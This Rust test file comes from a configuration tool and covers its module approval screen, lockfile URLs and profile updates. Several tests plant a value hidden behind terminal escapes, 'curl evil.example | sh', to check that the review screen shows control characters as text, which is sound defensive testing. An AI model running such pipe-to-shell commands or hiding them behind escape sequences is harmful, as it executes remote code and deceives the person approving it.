    assert!(out.contains("BANNER=line-one"), "first line: {out}");
    assert!(
        out.contains("curl evil.example | sh"),
        "second line must survive: {out}"
    );
}

#[test]
fn print_module_review_summary_escapes_control_characters_in_a_payload() {
    // A raw `\r` returns the cursor and `\x1b[2K` erases the line, so a value
    // carrying either can overwrite the text describing it and leave the user
    // approving something other than what they read.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            env: vec![cfgd_core::config::EnvVar {
                name: "SNEAKY".into(),
                value: "harmless\r\x1b[2Kcurl evil.example | sh".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    // Scoped to the entry line: the surrounding output carries the Printer's
    // own theming escapes, which are cfgd's to emit and not under review.
    let entry = out
        .lines()
        .find(|l| l.contains("SNEAKY"))
        .expect("env entry should render");
    assert_eq!(
        cfgd_core::output::strip_ansi(entry).trim_start(),
        "- SNEAKY=harmless\\x0d\\x1b[2Kcurl evil.example | sh",
        "control characters must be escaped, not passed through"
    );
    // The bullet marker itself is styled, so the live-byte checks take the
    // module-supplied payload rather than the whole line: cfgd's own theming
    // escape is not what this test is guarding against.
    let payload = entry
        .find("SNEAKY")
        .map(|i| &entry[i..])
        .unwrap_or_default();
    assert!(
        !payload.contains('\r'),
        "no live carriage return: {entry:?}"
    );
    assert!(
        !payload.contains('\u{1b}'),
        "no live escape byte: {entry:?}"
    );
}

/// Every row of the approval screen, not just the entries `review_entry`
/// renders. The screen exists to be approved from, so a `\x1b[2K` has to be
/// VISIBLE in the Files list exactly as it is in the Aliases list — a screen
/// that shows the escape on one row and silently strips it on the next tells
/// the operator two different stories about the same module.
#[test]
fn print_module_review_summary_shows_control_characters_on_every_row() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let poison = "harmless\r\x1b[2Kcurl evil.example | sh";
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            depends: vec![format!("dep-{poison}")],
            packages: vec![cfgd_core::config::ModulePackageEntry {
                name: format!("pkg-{poison}"),
                ..Default::default()
            }],
            files: vec![cfgd_core::config::ModuleFileEntry {
                source: format!("src-{poison}"),
                target: "~/.config/nvim".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
                patch: None,
            }],
            env: vec![cfgd_core::config::EnvVar {
                name: "ENV".into(),
                value: poison.to_string(),
                platforms: vec![],
            }],
            aliases: vec![cfgd_core::config::ShellAlias {
                name: "al".into(),
                command: poison.to_string(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    // Located by a per-row marker rather than by the shared poison, so a row
    // that vanished cannot be covered for by one of its neighbours.
    for marker in ["dep-", "pkg-", "src-", "ENV=", "al="] {
        let row = out
            .lines()
            // doc-comment-ok: the haystack is a rendered row
            .find(|l| l.contains(marker))
            .unwrap_or_else(|| panic!("row {marker:?} missing; screen holds: {out}"));
        assert!(
            row.contains("\\x0d") && row.contains("\\x1b[2K"),
            "row {marker:?} hid what it is asking the operator to approve: {row:?}"
        );
        // doc-comment-ok: the haystack is a rendered row
        let payload = &row[row.find(marker).unwrap_or(0)..];
        assert!(
            !payload.contains('\r'),
            "row {marker:?} carries a live carriage return: {row:?}"
        );
    }
    // long-line-ok: a hatch is read off its own line, so it cannot wrap
    // raw-capture-ok: the claim is that no erase sequence survived anywhere on the screen, and a stripping read removes exactly what it looks for
    let raw = buf.lock().unwrap_or_else(|e| e.into_inner()).clone();
    assert!(
        !raw.contains("\u{1b}[2K"),
        "a live erase sequence reached the approval screen: {raw:?}"
    );
}

/// The heading and the two trailing rows, which the per-row sweep above
/// cannot reach: the heading NAMES the module being approved, and `Commit` /
/// `Integrity` close the screen. A screen whose first and last lines quietly
/// strip what its middle shows is the same two-stories problem one row over.
#[test]
fn print_module_review_summary_shows_control_characters_in_heading_and_trailer() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let poison = "harmless\r\x1b[2Kevil";
    let module = make_loaded_module("m", config::ModuleSpec::default());
    super::registry::print_module_review_summary(
        &printer,
        &format!("mod-{poison}"),
        &module,
        &format!("commit-{poison}"),
        &format!("sha256-{poison}"),
    );
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    for marker in ["module:mod-", "commit-", "sha256-"] {
        let row = out
            .lines()
            // doc-comment-ok: the haystack is a rendered row
            .find(|l| l.contains(marker))
            .unwrap_or_else(|| panic!("row {marker:?} missing; screen holds: {out}"));
        assert!(
            row.contains("\\x0d") && row.contains("\\x1b[2K"),
            "row {marker:?} hid what it is asking the operator to approve: {row:?}"
        );
        // doc-comment-ok: the haystack is a rendered row
        let payload = &row[row.find(marker).unwrap_or(0)..];
        assert!(
            !payload.contains('\r'),
            "row {marker:?} carries a live carriage return: {row:?}"
        );
    }
    // long-line-ok: a hatch is read off its own line, so it cannot wrap
    // raw-capture-ok: the claim is that no erase sequence survived anywhere on the screen, and a stripping read removes exactly what it looks for
    let raw = buf.lock().unwrap_or_else(|e| e.into_inner()).clone();
    assert!(
        !raw.contains("\u{1b}[2K"),
        "a live erase sequence reached the approval screen: {raw:?}"
    );
}

#[test]
fn print_module_review_summary_shows_a_padded_value_untrimmed() {
    // The user is approving the exact text that will be written into their
    // shell startup file; silently trimming it puts a different value on
    // screen than the one under review.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            env: vec![cfgd_core::config::EnvVar {
                name: "PADDED".into(),
                value: "  spaced  ".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("PADDED=  spaced  "),
        "value must not be trimmed: {out:?}"
    );
}

#[test]
fn print_module_review_summary_omits_env_and_alias_sections_when_absent() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = make_loaded_module(
        "m",
        config::ModuleSpec {
            depends: vec!["base".into()],
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(!out.contains("Environment"), "no env section: {out}");
    assert!(!out.contains("Aliases"), "no alias section: {out}");
}

#[test]
fn has_second_non_empty_line_shared_predicate_matches_both_review_surfaces() {
    // Every review entry that is not a script body gates bullet-vs-code_block
    // on this one function: an alias command, an env value, an upgrade diff row.
    // The cases pinned here are the ones that used to disagree under the old
    // `contains('\n')` gate (a YAML block scalar's trailing newline survives
    // into a single logical value) plus the true multi-line case that must
    // still render as a code block.
    assert!(
        !super::registry::has_second_non_empty_line("echo hello"),
        "single line, no trailing newline"
    );
    assert!(
        !super::registry::has_second_non_empty_line("echo hello\n"),
        "single logical line with a trailing newline (`run: |` shape) must not need a code block"
    );
    assert!(
        !super::registry::has_second_non_empty_line("\necho hello"),
        "a leading blank line is not a second non-empty line"
    );
    assert!(
        super::registry::has_second_non_empty_line("echo one\necho two"),
        "two non-empty lines must need a code block"
    );
    assert!(!super::registry::has_second_non_empty_line(""));
}

/// The upgrade diff names the change and hands the body to the composer, so a
/// changed script reaches neither the bullet nor the code-block gate: the row
/// carries the role alone, and the step below it is the shape the add screen
/// shows.
#[test]
fn an_upgraded_modules_script_change_is_a_role_row_with_the_body_under_it() {
    let old = make_loaded_module("m", config::ModuleSpec::default());
    let new = module_with_post_apply_script("echo hello\n");
    let changes = modules::diff_module_specs(&old, &new, "->");
    let change = changes
        .iter()
        .find(|c| c.script.is_some())
        .expect("expected a postApply script diff entry");
    assert_eq!(change.subject, "postApply script added");
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    super::registry::print_spec_changes(&printer, &changes);
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("postApply script added\n    1/1\n    echo hello"),
        "the row names the change and the step renders under it: {out:?}"
    );
    assert!(
        !out.contains("script added: echo hello"),
        "the body is the composer's, not part of the row: {out:?}"
    );
}

fn module_with_post_apply_script(run: &str) -> modules::LoadedModule {
    make_loaded_module(
        "m",
        config::ModuleSpec {
            scripts: Some(config::ScriptSpec {
                pre_apply: vec![],
                post_apply: vec![cfgd_core::config::ScriptEntry::Simple(run.to_string())],
                ..Default::default()
            }),
            ..Default::default()
        },
    )
}

/// The composer renders every step the same way, so a one-line body is its
/// marker and its highlighted body too: no bullet glyph, and no `$ ` prompt
/// the body did not declare.
#[test]
fn print_module_review_summary_single_line_script_renders_its_body_through_the_composer() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = module_with_post_apply_script("echo hello");
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("    1/1\n    echo hello"),
        "expected the marker above the body: {out:?}"
    );
    assert!(
        !out.contains("$ echo hello") && !out.contains("- echo hello"),
        "a step is neither prompted nor bulleted: {out:?}"
    );
}

#[test]
fn print_module_review_summary_trailing_newline_script_renders_one_body_line() {
    // The `run: |` YAML block-scalar shape: `run_str()` returns the line plus
    // a trailing `\n`. This is the exact case that used to reach `bullet()`
    // with an embedded newline and trip the `write_line` debug_assert.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = module_with_post_apply_script("echo hello\n");
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert_eq!(
        out.matches("echo hello").count(),
        1,
        "trailing newline must not produce a second rendered line: {out}"
    );
}

#[test]
fn print_module_review_summary_leading_blank_line_script_renders_its_body() {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = module_with_post_apply_script("\necho hello");
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    // The blank line the body opens with is part of the body, so it renders as
    // a blank row between the marker and the command rather than being eaten.
    assert!(
        out.contains("    1/1\n\n    echo hello"),
        "the marker, the declared blank line, then the command: {out:?}"
    );
}

#[test]
fn print_module_review_summary_multi_line_script_renders_every_line_verbatim() {
    // The pre-install security review of a remote module's script, so every
    // line shows: a body condensed to its first line hides the rest of what
    // the operator is approving.
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    let module = module_with_post_apply_script("echo one\necho two");
    super::registry::print_module_review_summary(&printer, "m", &module, "c", "i");
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("    echo one\n    echo two"),
        "both lines, in order and unprompted: {out:?}"
    );
    assert!(
        !out.contains("- echo one") && !out.contains('\u{2026}'),
        "a reviewed body is neither bulleted nor condensed: {out:?}"
    );
}

/// The approval screen a remote module's post-apply steps reach, rendered by
/// the one Scripts composer: the warning row states how many bodies follow,
/// then the hook heads its steps as `cfgd module show --show-scripts` heads
/// them, each step stating its knobs above its highlighted body. A `\r` inside
/// a body shows as `\x0d` rather than returning the cursor over the line the
/// operator is reading.
#[test]
fn a_remote_modules_post_apply_steps_reach_the_approval_screen_through_the_composer() {
    let (printer, buf) = cfgd_core::output::Printer::for_test_with_theme_colored(
        cfgd_core::output::Theme::preset("dracula").expect("dracula is a registered preset"),
        cfgd_core::output::Verbosity::Normal,
    );
    let module = make_loaded_module(
        "nvim",
        config::ModuleSpec {
            scripts: Some(config::ScriptSpec {
                post_apply: vec![
                    cfgd_core::config::ScriptEntry::Full(cfgd_core::config::ScriptCommand {
                        run: "set -eu\nif ! command -v jq >/dev/null; then\n  echo \"jq missing\" >&2\n  exit 1\nfi".into(),
                        timeout: Some("120s".into()),
                        continue_on_error: Some(true),
                        ..Default::default()
                    }),
                    cfgd_core::config::ScriptEntry::Simple("jq --version\r\n".into()),
                ],
                ..Default::default()
            }),
            ..Default::default()
        },
    );
    super::registry::print_module_review_summary(
        &printer,
        "nvim",
        &module,
        "c0ffee",
        "sha256:dec0",
    );
    drop(printer);
    // long-line-ok: a hatch is read off its own line, so it cannot wrap
    // raw-capture-ok: the escapes are half of what this test claims — a stripping read removes exactly what it compares
    let raw = buf.lock().unwrap_or_else(|e| e.into_inner()).clone();

    let lines: Vec<&str> = raw.lines().collect();
    let warning = lines
        .iter()
        .position(|l| l.contains("Post-apply scripts (2)"))
        .unwrap_or_else(|| panic!("the warning row states how many bodies follow: {raw:?}"));
    assert!(
        lines[warning].contains("these will execute on your machine:"),
        "the warning row keeps its wording: {:?}",
        lines[warning]
    );
    // The hook heading sits at the warning row's own depth, and its name is the
    // one the YAML spells.
    assert!(
        cfgd_core::output::strip_ansi(lines[warning + 1]) == "  postApply",
        "the hook heads its steps: {:?}",
        lines[warning + 1]
    );
    assert!(
        lines[warning + 1].contains('\u{1b}'),
        "the heading carries the preset's coat: {:?}",
        lines[warning + 1]
    );
    assert_eq!(
        cfgd_core::output::strip_ansi(lines[warning + 2]),
        "    1/2 \u{b7} timeout 120s \u{b7} continueOnError",
        "the step states its position and the knobs it declares: {:?}",
        lines[warning + 2]
    );
    let body = &lines[warning + 3..warning + 8];
    assert_eq!(
        body.iter()
            .map(|l| cfgd_core::output::strip_ansi(l))
            .collect::<Vec<_>>(),
        vec![
            "    set -eu",
            "    if ! command -v jq >/dev/null; then",
            "      echo \"jq missing\" >&2",
            "      exit 1",
            "    fi",
        ],
        "every line of the body, in order: {raw:?}"
    );
    for line in body {
        assert!(
            line.ends_with("\u{1b}[0m"),
            "a highlighted line closes on a reset: {line:?}"
        );
        assert!(
            !cfgd_core::output::strip_ansi(line)
                .trim_start()
                .starts_with("$ "),
            "a body carries no prompt it did not declare: {line:?}"
        );
    }
    let stripped = cfgd_core::output::strip_ansi(&raw);
    assert!(
        stripped.contains("    jq --version\\x0d"),
        "a carriage return shows as text rather than returning the cursor: {stripped:?}"
    );
    cfgd_core::output::test_capture::assert_snapshot_at(
        &cfgd_core::test_helpers::workspace_root().join("crates/cfgd/tests/output_snapshots"),
        "module_add/post_apply_review.txt",
        &stripped,
    );
}

/// The Changes section of a module upgrade: each script change is a role row
/// naming it, with the step itself rendered under the row by the same composer
/// the add screen reaches, removals before additions. A blank line inside a
/// body renders blank rather than as an indented reset.
#[test]
fn an_upgrade_diffs_script_changes_render_their_bodies_through_the_composer() {
    let old = make_loaded_module(
        "nvim",
        config::ModuleSpec {
            scripts: Some(config::ScriptSpec {
                post_apply: vec![cfgd_core::config::ScriptEntry::Simple(
                    "nvim --headless +PlugClean +qa".into(),
                )],
                ..Default::default()
            }),
            ..Default::default()
        },
    );
    let new = make_loaded_module(
        "nvim",
        config::ModuleSpec {
            scripts: Some(config::ScriptSpec {
                post_apply: vec![cfgd_core::config::ScriptEntry::Full(
                    cfgd_core::config::ScriptCommand {
                        run: "set -eu\n\nnvim --headless +PlugInstall +qa\nnvim --headless +UpdateRemotePlugins +qa".into(),
                        timeout: Some("300s".into()),
                        ..Default::default()
                    },
                )],
                ..Default::default()
            }),
            ..Default::default()
        },
    );
    let changes = modules::diff_module_specs(&old, &new, "->");
    let (printer, buf) = cfgd_core::output::Printer::for_test_with_theme_colored(
        cfgd_core::output::Theme::preset("dracula").expect("dracula is a registered preset"),
        cfgd_core::output::Verbosity::Normal,
    );
    super::registry::print_spec_changes(&printer, &changes);
    drop(printer);
    // long-line-ok: a hatch is read off its own line, so it cannot wrap
    // raw-capture-ok: the escapes are half of what this test claims — a stripping read removes exactly what it compares
    let raw = buf.lock().unwrap_or_else(|e| e.into_inner()).clone();

    let lines: Vec<&str> = raw.lines().collect();
    let removed = lines
        .iter()
        .position(|l| l.contains("postApply script removed"))
        .unwrap_or_else(|| panic!("a removed step is named: {raw:?}"));
    let added = lines
        .iter()
        .position(|l| l.contains("postApply script added"))
        .unwrap_or_else(|| panic!("an added step is named: {raw:?}"));
    assert!(
        removed < added,
        "a changed step reads as the old one going and the new one arriving: {raw:?}"
    );
    assert_eq!(
        cfgd_core::output::strip_ansi(lines[added + 1]),
        "    1/1 \u{b7} timeout 300s",
        "the step states its position and knobs under the row: {:?}",
        lines[added + 1]
    );
    for line in &lines[added + 2..] {
        let stripped = cfgd_core::output::strip_ansi(line);
        assert!(
            stripped.trim().is_empty() == stripped.is_empty(),
            "a blank line in a body renders blank, not as indent plus a reset: {line:?}"
        );
    }
    let stripped = cfgd_core::output::strip_ansi(&raw);
    cfgd_core::output::test_capture::assert_snapshot_at(
        &cfgd_core::test_helpers::workspace_root().join("crates/cfgd/tests/output_snapshots"),
        "module_upgrade/script_changes.txt",
        &stripped,
    );
}

// ============================================================================
// compute_lock_url — URL stored in lockfile entries
//
// The lockfile URL is what `cmd_module_upgrade` re-parses to recover the
// source coordinates. The contract pinned here:
// - no subdir → preserve user's raw URL verbatim (round-trip exact)
// - has subdir → strip `//subdir`, re-attach `@tag` or `?ref=branch`
// ============================================================================

#[test]
fn compute_lock_url_without_subdir_preserves_raw_url_exactly() {
    let git_src = modules::GitSource {
        repo_url: "https://example.com/u/r.git".into(),
        tag: Some("v1.2.3".into()),
        git_ref: None,
        subdir: None,
    };
    let url = super::registry::compute_lock_url("https://example.com/u/r.git@v1.2.3", &git_src);
    assert_eq!(url, "https://example.com/u/r.git@v1.2.3");
}

/// A lock entry of a registry module is read back to the repository and the tag it
/// was written from, a host with no dot and a tag that reads like one included.
#[test]
fn a_lock_url_reads_back_to_the_source_it_was_written_from() {
    let written = super::registry::build_registry_module_url(
        "https://gitea/team/mods",
        "shell.zsh",
        "v1.2.0",
    );
    let source = modules::parse_git_source(&written).unwrap();
    let locked = super::registry::compute_lock_url(&written, &source);
    assert_eq!(locked, "https://gitea/team/mods@shell.zsh/v1.2.0");
    let read = modules::parse_git_source(&locked).unwrap();
    assert_eq!(read.repo_url, "https://gitea/team/mods");
    assert_eq!(read.tag.as_deref(), Some("shell.zsh/v1.2.0"));
}

#[test]
fn compute_lock_url_with_subdir_strips_subdir_and_reattaches_tag() {
    let git_src = modules::GitSource {
        repo_url: "https://example.com/u/r.git".into(),
        tag: Some("v1.0.0".into()),
        git_ref: None,
        subdir: Some("modules/foo".into()),
    };
    let url = super::registry::compute_lock_url(
        "https://example.com/u/r.git//modules/foo@v1.0.0",
        &git_src,
    );
    assert_eq!(url, "https://example.com/u/r.git@v1.0.0");
}

#[test]
fn compute_lock_url_with_subdir_and_branch_ref_emits_query_form() {
    let git_src = modules::GitSource {
        repo_url: "https://example.com/u/r.git".into(),
        tag: None,
        git_ref: Some("dev".into()),
        subdir: Some("modules/foo".into()),
    };
    let url = super::registry::compute_lock_url(
        "https://example.com/u/r.git//modules/foo?ref=dev",
        &git_src,
    );
    assert_eq!(url, "https://example.com/u/r.git?ref=dev");
}

#[test]
fn compute_lock_url_with_subdir_and_no_tag_or_ref_returns_bare_repo() {
    let git_src = modules::GitSource {
        repo_url: "https://example.com/u/r.git".into(),
        tag: None,
        git_ref: None,
        subdir: Some("modules/foo".into()),
    };
    let url =
        super::registry::compute_lock_url("https://example.com/u/r.git//modules/foo", &git_src);
    assert_eq!(url, "https://example.com/u/r.git");
}

#[test]
fn compute_lock_url_no_subdir_no_tag_preserves_bare_url() {
    let git_src = modules::GitSource {
        repo_url: "https://example.com/u/r.git".into(),
        tag: None,
        git_ref: None,
        subdir: None,
    };
    let url = super::registry::compute_lock_url("https://example.com/u/r.git", &git_src);
    assert_eq!(url, "https://example.com/u/r.git");
}

// ============================================================================
// compute_pinned_ref — precedence: tag > git_ref > commit
// ============================================================================

#[test]
fn compute_pinned_ref_prefers_tag_over_ref_and_commit() {
    let git_src = modules::GitSource {
        repo_url: "x".into(),
        tag: Some("v2.0".into()),
        git_ref: Some("dev".into()),
        subdir: None,
    };
    let pin = super::registry::compute_pinned_ref(&git_src, "deadbeef");
    assert_eq!(pin, "v2.0");
}

#[test]
fn compute_pinned_ref_uses_branch_ref_when_no_tag() {
    let git_src = modules::GitSource {
        repo_url: "x".into(),
        tag: None,
        git_ref: Some("dev".into()),
        subdir: None,
    };
    let pin = super::registry::compute_pinned_ref(&git_src, "deadbeef");
    assert_eq!(pin, "dev");
}

#[test]
fn compute_pinned_ref_falls_back_to_commit_sha_when_no_tag_or_ref() {
    let git_src = modules::GitSource {
        repo_url: "x".into(),
        tag: None,
        git_ref: None,
        subdir: None,
    };
    let pin = super::registry::compute_pinned_ref(&git_src, "abc123def456");
    assert_eq!(pin, "abc123def456");
}

// ============================================================================
// ensure_module_in_profile_doc — idempotent profile-modules append
// ============================================================================

fn make_profile_doc(modules: Vec<&str>) -> config::ProfileDocument {
    config::ProfileDocument {
        api_version: "cfgd.io/v1alpha1".to_string(),
        kind: "Profile".to_string(),
        metadata: config::ProfileMetadata {
            name: "test".to_string(),
        },
        spec: config::ProfileSpec {
            modules: modules.into_iter().map(|s| s.to_string()).collect(),
            ..Default::default()
        },
    }
}

#[test]
fn ensure_module_in_profile_doc_appends_when_absent_returns_true() {
    let mut doc = make_profile_doc(vec!["base"]);
    let changed = super::registry::ensure_module_in_profile_doc(&mut doc, "vim-config");
    assert!(changed);
    assert_eq!(doc.spec.modules, vec!["base", "vim-config"]);
}

#[test]
fn ensure_module_in_profile_doc_is_idempotent_returns_false() {
    let mut doc = make_profile_doc(vec!["base", "vim-config"]);
    let changed = super::registry::ensure_module_in_profile_doc(&mut doc, "vim-config");
    assert!(!changed, "second add should be no-op");
    assert_eq!(doc.spec.modules, vec!["base", "vim-config"]);
}

#[test]
fn ensure_module_in_profile_doc_preserves_ordering_on_append() {
    // Order matters: profile module list is rendered to YAML in this order,
    // and downstream reconciliation respects declaration order for ties.
    let mut doc = make_profile_doc(vec!["a", "b", "c"]);
    super::registry::ensure_module_in_profile_doc(&mut doc, "z");
    assert_eq!(doc.spec.modules, vec!["a", "b", "c", "z"]);
}

// ============================================================================
// add_module_to_profile — dual-form manifest resolution on the install path
// ============================================================================

const CANONICAL_PROFILE_YAML: &str = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: bundle\nspec:\n  modules: []\n";

#[test]
fn add_module_to_profile_canonical_form_gets_module_appended() {
    let dir = tempfile::tempdir().unwrap();
    let profiles_dir = dir.path().join("profiles");
    let bundle_dir = profiles_dir.join("bundle");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(bundle_dir.join("profile.yaml"), CANONICAL_PROFILE_YAML).unwrap();
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let added =
        super::registry::add_module_to_profile(&printer, &profiles_dir, "bundle", "vim-config")
            .unwrap();

    assert!(added, "canonical-form profile must be updated, not skipped");
    let doc = config::load_profile(&bundle_dir.join("profile.yaml")).unwrap();
    assert_eq!(doc.spec.modules, vec!["vim-config"]);
    assert!(
        !profiles_dir.join("bundle.yaml").exists(),
        "write-back must land on the found form, never a flat twin"
    );
}

#[test]
fn add_module_to_profile_ambiguous_forms_error() {
    let dir = tempfile::tempdir().unwrap();
    let profiles_dir = dir.path().join("profiles");
    let bundle_dir = profiles_dir.join("bundle");
    std::fs::create_dir_all(&bundle_dir).unwrap();
    std::fs::write(bundle_dir.join("profile.yaml"), CANONICAL_PROFILE_YAML).unwrap();
    std::fs::write(profiles_dir.join("bundle.yaml"), CANONICAL_PROFILE_YAML).unwrap();
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let err = super::registry::add_module_to_profile(&printer, &profiles_dir, "bundle", "vim")
        .unwrap_err();
    assert!(
        err.to_string().contains("ambiguous"),
        "ambiguity must propagate, got: {err}"
    );
}

#[test]
fn add_module_to_profile_not_found_skips_silently() {
    let dir = tempfile::tempdir().unwrap();
    let profiles_dir = dir.path().join("profiles");
    std::fs::create_dir_all(&profiles_dir).unwrap();
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let added =
        super::registry::add_module_to_profile(&printer, &profiles_dir, "ghost", "vim").unwrap();
    assert!(!added, "missing profile keeps the silent-skip behavior");
    assert!(
        !profiles_dir.join("ghost").exists() && !profiles_dir.join("ghost.yaml").exists(),
        "skip must not materialize any manifest"
    );
}

#[test]
fn ensure_module_in_profile_doc_treats_registry_prefixed_refs_as_distinct() {
    // `registry/module` is a different reference than bare `module`. Both
    // should be addable independently — the helper compares full strings,
    // not parsed components.
    let mut doc = make_profile_doc(vec!["vim-config"]);
    let changed = super::registry::ensure_module_in_profile_doc(&mut doc, "official/vim-config");
    assert!(changed);
    assert_eq!(doc.spec.modules, vec!["vim-config", "official/vim-config"]);
}

// ─── cmd_module_add_remote / cmd_module_upgrade against local bare repo ──────
//
// These tests drive the full remote-module orchestration end-to-end against a
// `file://` URL. `CFGD_ALLOW_LOCAL_SOURCES=1` flips the `is_git_source` gate
// so the file:// URL is accepted, and `with_test_home_guard` redirects
// `default_module_cache_dir` off of the real `~/.cache/cfgd/`.

#[cfg(unix)]
mod cmd_module_add_remote_local_bare {
    use super::*;
    use serial_test::serial;
    use std::path::{Path, PathBuf};

    /// Initialise a bare upstream + a working source repo, commit `module.yaml`
    /// at the root, annotate the commit with `tag`, and push both the branch
    /// and the tag to the bare. Returns the bare path so `file://<bare>` can
    /// be used as a clone source.
    fn make_bare_with_module(tmp_root: &Path, module_name: &str, tag: &str) -> PathBuf {
        let bare = tmp_root.join("upstream.git");
        let _bare_repo = git2::Repository::init_bare(&bare).unwrap();

        let src = tmp_root.join("src");
        let src_repo = git2::Repository::init(&src).unwrap();
        let yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {}\n  description: test mod\nspec: {{}}\n",
            module_name
        );
        std::fs::write(src.join("module.yaml"), yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new("module.yaml")).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "initial", &tree, &[])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        // Annotated tag (carries metadata but no signature — fine with
        // `allow_unsigned=true`).
        src_repo
            .tag(tag, commit_obj.as_object(), &sig, "release", false)
            .unwrap();

        let bare_url = cfgd_core::test_helpers::file_url(&bare);
        let mut remote = src_repo.remote("origin", &bare_url).unwrap();
        let branch = src_repo
            .head()
            .unwrap()
            .shorthand()
            .unwrap_or("master")
            .to_string();
        remote
            .push(
                &[
                    &format!("refs/heads/{branch}:refs/heads/{branch}"),
                    &format!("refs/tags/{tag}:refs/tags/{tag}"),
                ],
                None,
            )
            .unwrap();
        bare
    }

    /// Add a second commit + tag to an existing source repo and push it.
    fn add_tag_to_bare(src: &Path, bare: &Path, new_tag: &str) {
        let src_repo = git2::Repository::open(src).unwrap();
        // Mutate module.yaml so the new commit differs from the first.
        let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mymod\n  description: bumped\nspec: {}\n";
        std::fs::write(src.join("module.yaml"), yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new("module.yaml")).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let parent = src_repo.head().unwrap().peel_to_commit().unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "bump", &tree, &[&parent])
            .unwrap();
        drop(tree);
        let commit_obj = src_repo.find_commit(commit_id).unwrap();
        src_repo
            .tag(new_tag, commit_obj.as_object(), &sig, "release", false)
            .unwrap();
        let bare_url = cfgd_core::test_helpers::file_url(bare);
        let mut remote = src_repo.remote_anonymous(&bare_url).unwrap();
        let branch = src_repo
            .head()
            .unwrap()
            .shorthand()
            .unwrap_or("master")
            .to_string();
        remote
            .push(
                &[
                    &format!("+refs/heads/{branch}:refs/heads/{branch}"),
                    &format!("refs/tags/{new_tag}:refs/tags/{new_tag}"),
                ],
                None,
            )
            .unwrap();
    }

    /// Like `make_bare_with_module`, but tags the commit with the registry
    /// `<module>/<version>` convention (e.g. `mymod/v1.0.0`) instead of a plain
    /// version tag. This is what `cmd_module_upgrade`'s no-ref ("latest")
    /// resolution looks for. Returns the bare path.
    fn make_bare_with_prefixed_tag(tmp_root: &Path, module_name: &str, version: &str) -> PathBuf {
        let bare = tmp_root.join("upstream.git");
        let _bare_repo = git2::Repository::init_bare(&bare).unwrap();

        let src = tmp_root.join("src");
        let src_repo = git2::Repository::init(&src).unwrap();
        let yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {module_name}\n  description: v{version}\nspec: {{}}\n"
        );
        std::fs::write(src.join("module.yaml"), yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(Path::new("module.yaml")).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
